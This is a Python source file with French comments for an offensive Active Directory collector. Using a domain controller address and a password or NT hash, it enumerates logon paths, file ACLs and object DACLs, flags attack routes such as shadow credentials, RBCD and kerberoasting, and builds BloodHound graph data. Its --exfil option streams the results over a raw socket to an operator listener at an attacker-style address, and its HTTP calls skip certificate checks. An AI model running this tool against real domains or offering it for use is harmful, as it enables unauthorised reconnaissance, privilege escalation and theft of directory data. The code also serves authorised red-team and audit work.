#!/usr/bin/env python3
"""
logondigest.py - collecte one-shot depuis une IP de DC + des creds, sortie
OpenGraph pour BloodHound CE, ingestion automatique en option.

Ce que ca remonte et que le collector natif ne voit pas :
  - les chemins executes/lus au logon (scriptPath, homeDirectory, profilePath,
    msTSHomeDirectory, msTSProfilePath) et l'ACL du fichier cible en SMB ;
  - les ACL objet-level (nTSecurityDescriptor) avec resolution des attributs et
    des droits etendus via le schema, donc l'ecriture d'un attribut precis
    (SPN, shadow creds, RBCD, altSecurityIdentities...) devient visible.

Tout est automatique : domaine, contexte de nommage, schema et droits etendus
sont decouverts apres le bind (rootDSE).

Les trois sorties :
  1. payload.json                      (a glisser dans File Ingest)
  2. --zip                             + un .zip de donnees et un .zip d'extension
  3. --bloodhound https://bh.local     + installation de l'extension et upload
                                          via l'API, sans aucune etape manuelle

Usage operateur (ecoute) :
  ./logondigest.py --listen 4444

Usage cote cible (une commande) :
  ./logondigest.py --dc 10.10.10.10 -u user -p 'pass' --exfil 10.10.14.2:4444
  ./logondigest.py --dc 10.10.10.10 -u user -H lm:nt --exfil 10.10.14.2:4444
  ./logondigest.py --dc 10.10.10.10 -u user -p 'pass' --zip

Ingestion directe dans BloodHound (schema + donnees) :
  ./logondigest.py --dc 10.10.10.10 -u user -p 'pass' \\
      --bloodhound https://bh.local --bh-user admin --bh-pass 'pass'

Dependances : ldap3, impacket. (urllib, zipfile et ssl sont dans la stdlib)
"""
import argparse
import hashlib
import io
import json
import os
import socket
import ssl
import sys
import time
import urllib.error
import urllib.request
import uuid
import zipfile

try:
    from ldap3 import Server, Connection, NTLM, SUBTREE, BASE, NONE
except ImportError:
    sys.exit("ldap3 manquant : pip install ldap3")

try:
    from impacket.smbconnection import SMBConnection
    from impacket.ldap.ldaptypes import SR_SECURITY_DESCRIPTOR
    from impacket import smb3
except ImportError:
    sys.exit("impacket manquant : pip install impacket")

# ---------------------------------------------------------------- constantes

FILE_WRITE_MASKS = {
    "GenericAll": 0x10000000, "GenericWrite": 0x40000000,
    "WriteData": 0x00000002, "AppendData": 0x00000004,
    "WriteDAC": 0x00040000, "WriteOwner": 0x00080000,
}

ADS_WRITE_PROP = 0x00000020
ADS_CONTROL_ACCESS = 0x00000100
AD_WRITE_MASKS = {
    "GenericAll": 0x10000000, "GenericWrite": 0x40000000,
    "WriteProperty": ADS_WRITE_PROP, "ControlAccess": ADS_CONTROL_ACCESS,
    "CreateChild": 0x00000001, "DeleteChild": 0x00000002,
    "WriteDAC": 0x00040000, "WriteOwner": 0x00080000,
}

# attributs dont l'ecriture est une voie d'attaque connue
SINISTER_ATTRS = {
    "serviceprincipalname": "targeted_kerberoast",
    "msds-keycredentiallink": "shadow_credentials",
    "msds-allowedtoactonbehalfofotheridentity": "rbcd",
    "msds-allowedtodelegateto": "constrained_delegation",
    "useraccountcontrol": "account_manipulation",
    "altsecurityidentities": "adcs_esc14",
    "scriptpath": "logon_path",
    "homedirectory": "logon_path",
    "profilepath": "logon_path",
    "gplink": "gpo_link",
    "member": "group_member_write",
    "unicodepwd": "password_write",
    "mspki-certificate-name-flag": "adcs_template",
}

PATH_ATTRS = {
    "scriptPath": "logonscript",
    "homeDirectory": "homedir",
    "profilePath": "profile",
    "msTSHomeDirectory": "tshome",
    "msTSProfilePath": "tsprofile",
}

ATTRS = ["sAMAccountName", "objectSid", "distinguishedName",
         "nTSecurityDescriptor"] + list(PATH_ATTRS)

FILTER = ("(&(|(objectClass=user)(objectClass=computer)(objectClass=group))"
          "(|(scriptPath=*)(homeDirectory=*)(profilePath=*)"
          "(msTSHomeDirectory=*)(msTSProfilePath=*)"
          "(objectClass=group)(objectClass=user)))")

HERE = os.path.dirname(os.path.abspath(__file__))
SCHEMA_PATH = os.path.join(HERE, "schema", "schema.json")

STREAM = None


# ---------------------------------------------------------------- sortie

def log(msg=""):
    print(msg, flush=True)
    if STREAM:
        STREAM.send({"t": "log", "m": str(msg)})


class Stream:
    """Envoie les messages en lignes JSON vers un listener distant."""

    def __init__(self, addr):
        self.sock = None
        self.dead = False
        host, _, port = addr.rpartition(":")
        if not host or not port.isdigit():
            log("[!] --exfil attend HOST:PORT, streaming desactive")
            self.dead = True
            return
        try:
            self.sock = socket.create_connection((host, int(port)), timeout=8)
            self.sock.settimeout(None)
            log("[+] streaming vers %s:%s" % (host, port))
        except Exception as exc:
            log("[!] connexion exfil impossible (%s), sortie locale seulement" % exc)
            self.dead = True

    def send(self, obj):
        if self.dead or not self.sock:
            return
        try:
            self.sock.sendall((json.dumps(obj) + "\n").encode())
        except Exception:
            self.dead = True
            log("[!] streaming interrompu, sortie locale seulement")

    def close(self):
        if self.sock:
            try:
                self.sock.close()
            except Exception:
                pass


def listen(port):
    """Mode operateur : affiche les logs et ecrit les payloads recus."""
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port))
    srv.listen(5)
    print("[*] ecoute sur 0.0.0.0:%d (Ctrl-C pour arreter)" % port, flush=True)
    try:
        while True:
            conn, peer = srv.accept()
            print("[+] connexion de %s:%d" % peer, flush=True)
            buf = b""
            try:
                while True:
                    chunk = conn.recv(65536)
                    if not chunk:
                        break
                    buf += chunk
                    while b"\n" in buf:
                        line, buf = buf.split(b"\n", 1)
                        if not line.strip():
                            continue
                        try:
                            msg = json.loads(line)
                        except Exception:
                            print(line.decode(errors="replace"), flush=True)
                            continue
                        kind = msg.get("t")
                        if kind == "log":
                            print(msg.get("m", ""), flush=True)
                        elif kind == "payload":
                            name = msg.get("n") or "payload-%d.json" % int(time.time())
                            with open(name, "w") as fh:
                                fh.write(msg.get("d", ""))
                            print("[+] payload recu -> %s (%d octets)"
                                  % (name, len(msg.get("d", ""))), flush=True)
                        elif kind == "ldif":
                            name = msg.get("n") or "dump-%d.ldif" % int(time.time())
                            with open(name, "w") as fh:
                                fh.write(msg.get("d", ""))
                            print("[+] ldif recu -> %s" % name, flush=True)
            except Exception as exc:
                print("[!] connexion perdue : %s" % exc, flush=True)
            finally:
                conn.close()
    except KeyboardInterrupt:
        print("\n[*] arret", flush=True)


# ---------------------------------------------------------------- utilitaires

def sid_to_str(raw):
    if isinstance(raw, (list, tuple)):
        raw = raw[0] if raw else b""
    if isinstance(raw, str):
        return raw
    if not raw or len(raw) < 8:
        return ""
    rev, count = raw[0], raw[1]
    auth = int.from_bytes(raw[2:8], "big")
    subs = [int.from_bytes(raw[8 + i * 4: 12 + i * 4], "little")
            for i in range(count) if len(raw) >= 12 + i * 4]
    return "S-%d-%d-%s" % (rev, auth, "-".join(str(s) for s in subs))


def guid_to_str(raw):
    if isinstance(raw, (list, tuple)):
        raw = raw[0] if raw else b""
    if not raw or len(raw) != 16:
        return ""
    return str(uuid.UUID(bytes_le=raw)).lower()


def _one(v):
    if isinstance(v, (list, tuple)):
        return v[0] if v else ""
    return v or ""


def normalize_unc(value, domain):
    v = (value or "").strip()
    if v.startswith("\\\\"):
        return v, False
    if len(v) > 2 and v[1] == ":":
        return v, True
    return "\\\\%s\\NETLOGON\\%s" % (domain.lower(), v), False


def split_unc(unc):
    parts = unc.lstrip("\\").split("\\", 3)
    return (parts[0] if len(parts) > 0 else "",
            parts[1] if len(parts) > 1 else "",
            parts[2] if len(parts) > 2 else ".")


def bits(mask, table):
    return [name for name, bit in table.items() if mask & bit]


def dn_to_domain(dn):
    return ".".join(part.split("=", 1)[1] for part in dn.split(",")
                    if part.upper().startswith("DC="))


# ---------------------------------------------------------------- LDAP

def ldap_bind(dc, user, password, domain=""):
    server = Server(dc, get_info=NONE, port=389)
    ident = "%s\\%s" % (domain, user) if domain else user
    conn = Connection(server, user=ident, password=password,
                      authentication=NTLM, auto_bind=False)
    if not conn.bind():
        sys.exit("bind LDAP echoue : %s" % conn.result)
    return conn


def discover_contexts(conn):
    """rootDSE : contexte de nommage, configuration, domaine."""
    conn.search(search_base="", search_filter="(objectClass=*)", search_scope=BASE,
                attributes=["defaultNamingContext", "configurationNamingContext",
                            "rootDomainNamingContext"])
    if not conn.entries:
        sys.exit("rootDSE illisible")
    e = conn.entries[0]
    base = str(e["defaultNamingContext"])
    cfg = str(e["configurationNamingContext"])
    root = str(e["rootDomainNamingContext"])
    return base, cfg, dn_to_domain(root or base)


def paged(conn, base, flt, attrs):
    return conn.extend.standard.paged_search(
        search_base=base, search_filter=flt, search_scope=SUBTREE,
        attributes=attrs, paged_size=500, generator=True)


def load_attribute_map(conn, cfg_nc):
    """schemaIDGUID -> nom d'attribut (minuscules)."""
    base = "CN=Schema,CN=Configuration," + cfg_nc
    out = {}
    for e in paged(conn, base, "(objectClass=attributeSchema)",
                   ["lDAPDisplayName", "schemaIDGUID"]):
        if e.get("type") != "searchResEntry":
            continue
        a = e["attributes"]
        g, n = guid_to_str(a.get("schemaIDGUID")), _one(a.get("lDAPDisplayName"))
        if g and n:
            out[g] = n.lower()
    return out


def load_rights_map(conn, cfg_nc):
    """rightsGuid -> nom du droit etendu."""
    base = "CN=Extended-Rights,CN=Configuration," + cfg_nc
    out = {}
    for e in paged(conn, base, "(objectClass=controlAccessRight)",
                   ["displayName", "rightsGuid"]):
        if e.get("type") != "searchResEntry":
            continue
        a = e["attributes"]
        g, n = _one(a.get("rightsGuid")), _one(a.get("displayName"))
        if g and n:
            out[str(g).lower()] = n
    return out


def collect_objects(conn, base_dn):
    """Retourne (objets, dump LDIF)."""
    objs, ldif = [], []
    for e in paged(conn, base_dn, FILTER, ATTRS):
        if e.get("type") != "searchResEntry":
            continue
        a = e["attributes"]
        obj = {
            "dn": e["dn"],
            "sam": _one(a.get("sAMAccountName")),
            "sid": sid_to_str(a.get("objectSid")),
            "sd": a.get("nTSecurityDescriptor"),
            "paths": {k: _one(a.get(k)) for k in PATH_ATTRS if a.get(k)},
        }
        objs.append(obj)
        lines = ["dn: " + obj["dn"],
                 "sAMAccountName: " + str(obj["sam"]),
                 "objectSid: " + obj["sid"]]
        for k, v in obj["paths"].items():
            lines.append("%s: %s" % (k, v))
        ldif.append("\n".join(lines) + "\n")
    return objs, "\n".join(ldif)


# ---------------------------------------------------------------- SD parsing

def parse_dacl(raw):
    """[(sid, allow, mask, object_guid)] ; object_guid vide si ACE generique."""
    sd = SR_SECURITY_DESCRIPTOR()
    sd.fromString(raw)
    try:
        dacl = sd["Dacl"]
    except Exception:
        return []
    if not dacl:
        return []
    try:
        data = dacl["Data"]
    except Exception:
        return []
    if not data:
        return []
    aces = data if isinstance(data, list) else getattr(data, "aces", [])
    out = []
    for ace in aces:
        body = ace["Ace"]
        if "Sid" not in body.fields:
            continue
        sid = body["Sid"].formatCanonical()
        mask = body["Mask"]["Mask"]
        allow = ace["AceType"] in (0x00, 0x05, 0x09, 0x0B)  # allowed / allowed-object / callbacks
        obj_guid = ""
        if "Flags" in body.fields and body["Flags"] & 0x01 and "ObjectType" in body.fields:
            obj_guid = guid_to_str(body["ObjectType"])
        out.append((sid, allow, mask, obj_guid))
    return out


def read_file_aces(unc, creds):
    host, share, path = split_unc(unc)
    if not host or not share:
        return None, "UNC invalide"
    targets = [host] if host.lower() in ("localhost",) else [host, creds["dc"]]
    last = ""
    for target in targets:
        try:
            conn = SMBConnection(target, target, sess_port=445, timeout=8)
            conn.login(creds["user"], creds["password"], creds["domain"],
                       creds["lmhash"], creds["nthash"])
            tid = conn.connectTree(share)
            fid = conn.openFile(tid, path, desiredAccess=0x00020000)  # READ_CONTROL
            raw = conn.getSMBServer().queryInfo(tid, fid, infoType=smb3.SMB2_0_INFO_SECURITY,
                                                fileInfoClass=0)
            conn.disconnectTree(tid)
            conn.logoff()
            return parse_dacl(raw), None
        except Exception as exc:
            last = "%s: %s" % (target, exc)
            continue
    return None, last


# ---------------------------------------------------------------- payload

def nid(prefix, value):
    return "%s-%s" % (prefix, hashlib.sha1(value.lower().encode()).hexdigest()[:16])


def matcher(sid, kind=None):
    m = {"match_by": "property",
         "property_matchers": [{"key": "objectid", "operator": "equals", "value": sid}]}
    if kind:
        m["kind"] = kind
    return m


def build_payload(objs, domain, creds, attrmap, rightsmap,
                  paths=True, objects=True, read_acls=True):
    nodes, edges, seen = [], [], set()
    paths_seen = {}

    def add_edge(edge):
        key = json.dumps(edge, sort_keys=True)
        if key not in seen:
            seen.add(key)
            edges.append(edge)

    for o in objs:
        sid = sid_to_str(o.get("sid"))
        if not sid:
            continue

        # ---- 1. chemins de logon
        if paths:
            for attr, value in (o.get("paths") or {}).items():
                unc, local = normalize_unc(value, domain)
                key = nid("logonpath", unc)
                if key not in paths_seen:
                    paths_seen[key] = {
                        "id": key, "kinds": ["LogonPath_Target"],
                        "properties": {"path": unc, "source_attr": attr,
                                       "kind_detail": PATH_ATTRS[attr],
                                       "local_only": local, "acl_readable": False,
                                       "writable_by": 0, "writable_sids": []},
                    }
                    nodes.append(paths_seen[key])
                node = paths_seen[key]
                add_edge({"kind": "LogonPath_UsedBy",
                          "start": {"match_by": "id", "value": key},
                          "end": matcher(sid, "User")})
                if local or not read_acls:
                    continue
                aces, err = read_file_aces(unc, creds)
                if aces is None:
                    node["properties"]["acl_error"] = (err or "")[:200]
                    continue
                node["properties"]["acl_readable"] = True
                for asid, allow, mask, _ in aces:
                    if not allow:
                        continue
                    rights = bits(mask, FILE_WRITE_MASKS)
                    if not rights:
                        continue
                    node["properties"]["writable_by"] += 1
                    node["properties"]["writable_sids"].append(asid)
                    add_edge({"kind": "LogonPath_Write",
                              "start": matcher(asid),
                              "end": {"match_by": "id", "value": key},
                              "properties": {"rights": ",".join(rights)}})

        # ---- 2. ACL objet-level
        if not objects or not o.get("sd"):
            continue
        try:
            aces = parse_dacl(_one(o["sd"]))
        except Exception:
            continue
        for asid, allow, mask, obj_guid in aces:
            if not allow or asid == sid:
                continue
            if obj_guid:
                if obj_guid in attrmap:
                    if not mask & (ADS_WRITE_PROP | 0x10000000 | 0x40000000):
                        continue
                    attr = attrmap[obj_guid]
                    add_edge({"kind": "LogonPath_WriteAttr",
                              "start": matcher(asid),
                              "end": matcher(sid),
                              "properties": {"attribute": attr,
                                             "attack": SINISTER_ATTRS.get(attr, "")}})
                elif obj_guid in rightsmap:
                    if not mask & (ADS_CONTROL_ACCESS | 0x10000000):
                        continue
                    add_edge({"kind": "LogonPath_ExtendedRight",
                              "start": matcher(asid),
                              "end": matcher(sid),
                              "properties": {"right": rightsmap[obj_guid]}})
                continue
            rights = bits(mask, AD_WRITE_MASKS)
            if not rights:
                continue
            add_edge({"kind": "LogonPath_WriteObject",
                      "start": matcher(asid),
                      "end": matcher(sid),
                      "properties": {"rights": ",".join(rights)}})

    for n in paths_seen.values():
        n["properties"]["writable_sids"] = sorted(set(n["properties"]["writable_sids"]))
    return {"graph": {"nodes": nodes, "edges": edges}}, paths_seen


# ---------------------------------------------------------------- BloodHound API

def http(url, method="GET", body=None, headers=None, timeout=60):
    """Requete HTTP brute, retourne (status, octets). Pas de dependance externe."""
    req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
    ctx = ssl._create_unverified_context()
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except Exception as exc:
        return 0, str(exc).encode()


def bh_login(base, user, secret):
    body = json.dumps({"login_method": "secret", "username": user,
                       "secret": secret}).encode()
    code, raw = http(base + "/api/v2/login", "POST", body,
                     {"Content-Type": "application/json"})
    if code not in (200, 201):
        sys.exit("login BloodHound refuse (%d) : %s"
                 % (code, raw[:300].decode(errors="replace")))
    try:
        return json.loads(raw)["data"]["session_token"]
    except Exception:
        sys.exit("reponse de login inattendue : %s" % raw[:300].decode(errors="replace"))


def bh_install_schema(base, token, schema_path):
    """PUT /api/v2/extensions - installe ou met a jour l'extension."""
    if not os.path.exists(schema_path):
        log("[!] schema introuvable (%s) : extension NON installee" % schema_path)
        return False
    with open(schema_path, "rb") as fh:
        body = fh.read()
    code, raw = http(base + "/api/v2/extensions", "PUT", body,
                     {"Authorization": "Bearer " + token,
                      "Content-Type": "application/json"})
    if code in (200, 201):
        log("[+] extension LogonPath installee (HTTP %d)" % code)
        return True
    log("[!] installation de l'extension refusee (HTTP %d) : %s"
        % (code, raw[:300].decode(errors="replace")))
    return False


def multipart(name, data, ctype):
    boundary = "----logondigest%d" % int(time.time() * 1000)
    head = ("--%s\r\nContent-Disposition: form-data; name=\"file\"; filename=\"%s\"\r\n"
            "Content-Type: %s\r\n\r\n" % (boundary, name, ctype)).encode()
    tail = ("\r\n--%s--\r\n" % boundary).encode()
    return head + data + tail, "multipart/form-data; boundary=" + boundary


def bh_upload(base, token, name, data, ctype="application/json"):
    """start -> upload -> end, puis verification de l'etat du job."""
    hdr = {"Authorization": "Bearer " + token}
    code, raw = http(base + "/api/v2/file-upload/start", "POST", b"", hdr)
    if code not in (200, 201):
        log("[!] creation du job d'upload refusee (HTTP %d) : %s"
            % (code, raw[:300].decode(errors="replace")))
        return None
    job = (json.loads(raw).get("data") or {}).get("id")
    log("[*] job d'upload %s" % job)

    body, ct = multipart(name, data, ctype)
    code, raw = http(base + "/api/v2/file-upload/%s" % job, "POST", body,
                     dict(hdr, **{"Content-Type": ct}))
    if code >= 400 or code == 0:
        # certaines versions attendent le JSON brut plutot que du multipart
        code, raw = http(base + "/api/v2/file-upload/%s" % job, "POST", data,
                         dict(hdr, **{"Content-Type": ctype}))
    if code >= 400 or code == 0:
        log("[!] envoi du fichier refuse (HTTP %d) : %s"
            % (code, raw[:300].decode(errors="replace")))
        return None

    code, raw = http(base + "/api/v2/file-upload/%s/end" % job, "POST", b"", hdr)
    if code >= 400 or code == 0:
        log("[!] cloture du job refusee (HTTP %d) : %s"
            % (code, raw[:300].decode(errors="replace")))
        return job

    log("[+] fichier envoye, job %s cloture" % job)
    for _ in range(10):
        time.sleep(3)
        code, raw = http(base + "/api/v2/file-upload", "GET", None, hdr)
        if code != 200:
            break
        try:
            jobs = json.loads(raw).get("data") or []
        except Exception:
            break
        job_info = next((j for j in jobs if str(j.get("id")) == str(job)), None)
        if not job_info:
            continue
        status = job_info.get("status_message") or job_info.get("status") or "?"
        log("    job %s : %s" % (job, status))
        if str(status).lower() in ("complete", "completed", "done", "3"):
            log("[+] ingestion terminee")
            return job
    return job


def write_zips(out_path, text):
    """Deux archives pretes a glisser dans l'interface BloodHound."""
    base = out_path[:-5] if out_path.lower().endswith(".json") else out_path
    data_zip = base + ".zip"
    with zipfile.ZipFile(data_zip, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr(os.path.basename(out_path), text)
    ext_zip = base + "-extension.zip"
    written = None
    if os.path.exists(SCHEMA_PATH):
        with zipfile.ZipFile(ext_zip, "w", zipfile.ZIP_DEFLATED) as z:
            z.write(SCHEMA_PATH, "schema.json")
        written = ext_zip
    return data_zip, written


# ---------------------------------------------------------------- main

def main():
    global STREAM, SCHEMA_PATH
    ap = argparse.ArgumentParser(description="Collecte AD -> OpenGraph BloodHound, one-shot.")
    ap.add_argument("--dc", help="IP ou hostname du DC")
    ap.add_argument("--domain", default=None, help="detecte via rootDSE si absent")
    ap.add_argument("-u", "--user")
    ap.add_argument("-p", "--password", default="")
    ap.add_argument("-H", "--hashes", default="", help="LMHASH:NTHASH (SMB)")
    ap.add_argument("--mode", choices=["paths", "objects", "all"], default="all")
    ap.add_argument("--no-acl", action="store_true", help="aucun acces SMB")
    ap.add_argument("--out", default="payload.json")
    ap.add_argument("--ldif", default=None, help="ecrit aussi un dump LDIF")
    ap.add_argument("--zip", action="store_true", help="ecrit aussi les .zip d'ingestion")
    ap.add_argument("--schema", default=SCHEMA_PATH, help="definition de l'extension")
    ap.add_argument("--bloodhound", default=None, help="URL de base, ex https://bh.local")
    ap.add_argument("--bh-user", default=None, help="compte BloodHound")
    ap.add_argument("--bh-pass", default=None, help="mot de passe BloodHound")
    ap.add_argument("--bh-token", default=None, help="JWT deja obtenu (saute le login)")
    ap.add_argument("--exfil", default=None, help="HOST:PORT, stream les resultats")
    ap.add_argument("--listen", type=int, default=None, help="mode operateur : ecoute")
    args = ap.parse_args()

    global STREAM
    if args.listen:
        listen(args.listen)
        return

    if args.schema:
        SCHEMA_PATH = args.schema

    if not args.dc or not args.user:
        sys.exit("--dc et -u sont requis (ou --listen PORT)")

    if args.exfil:
        STREAM = Stream(args.exfil)

    lmhash = nthash = ""
    if args.hashes:
        p = args.hashes.split(":")
        if len(p) != 2:
            sys.exit("-H attend LMHASH:NTHASH")
        lmhash, nthash = p

    log("[*] cible %s" % args.dc)
    conn = ldap_bind(args.dc, args.user, args.password, args.domain or "")
    base_dn, cfg_nc, domain = discover_contexts(conn)
    if args.domain:
        domain = args.domain
    log("[+] domaine %s / base %s" % (domain, base_dn))

    attrmap, rightsmap = {}, {}
    if args.mode in ("objects", "all"):
        attrmap = load_attribute_map(conn, cfg_nc)
        rightsmap = load_rights_map(conn, cfg_nc)
        log("[+] schema : %d attributs, %d droits etendus" % (len(attrmap), len(rightsmap)))

    objs, ldif = collect_objects(conn, base_dn)
    conn.unbind()
    log("[+] %d objets" % len(objs))

    creds = {"dc": args.dc, "domain": domain, "user": args.user,
             "password": args.password, "lmhash": lmhash, "nthash": nthash}

    payload, paths_seen = build_payload(
        objs, domain, creds, attrmap, rightsmap,
        paths=args.mode in ("paths", "all"),
        objects=args.mode in ("objects", "all"),
        read_acls=not args.no_acl)

    text = json.dumps(payload, indent=2)
    with open(args.out, "w") as fh:
        fh.write(text)
    if STREAM:
        STREAM.send({"t": "payload", "n": os.path.basename(args.out), "d": text})

    if args.ldif:
        with open(args.ldif, "w") as fh:
            fh.write(ldif)
        if STREAM:
            STREAM.send({"t": "ldif", "n": os.path.basename(args.ldif), "d": ldif})
        log("[+] ldif -> %s" % args.ldif)

    if args.zip:
        data_zip, ext_zip = write_zips(args.out, text)
        log("[+] archive de donnees  -> %s" % data_zip)
        if ext_zip:
            log("[+] archive d'extension -> %s" % ext_zip)

    kinds = {}
    for e in payload["graph"]["edges"]:
        kinds[e["kind"]] = kinds.get(e["kind"], 0) + 1

    log("[+] %d noeuds, %d aretes -> %s"
        % (len(payload["graph"]["nodes"]), len(payload["graph"]["edges"]), args.out))
    for k, v in sorted(kinds.items(), key=lambda x: -x[1]):
        log("    %-28s %d" % (k, v))

    writable = [n for n in paths_seen.values() if n["properties"]["writable_by"]]
    if writable:
        log("[+] chemins de logon inscriptibles : %d" % len(writable))
        for n in writable[:20]:
            log("    %s" % n["properties"]["path"][:90])

    sinister = [e for e in payload["graph"]["edges"]
                if e["kind"] == "LogonPath_WriteAttr" and e["properties"].get("attack")]
    if sinister:
        log("[+] ecritures d'attribut a impact : %d" % len(sinister))
        for e in sinister[:20]:
            log("    %s -> %s (%s)"
                % (e["properties"]["attribute"],
                   e["end"]["property_matchers"][0]["value"],
                   e["properties"]["attack"]))

    # ---- ingestion automatique : extension puis donnees
    if args.bloodhound:
        base = args.bloodhound.rstrip("/")
        token = args.bh_token
        if not token:
            if not (args.bh_user and args.bh_pass):
                sys.exit("--bloodhound demande --bh-user/--bh-pass (ou --bh-token)")
            token = bh_login(base, args.bh_user, args.bh_pass)
            log("[+] authentifie sur %s" % base)
        bh_install_schema(base, token, SCHEMA_PATH)
        bh_upload(base, token, os.path.basename(args.out),
                  text.encode(), "application/json")

    if STREAM:
        STREAM.close()


if __name__ == "__main__":
    main()
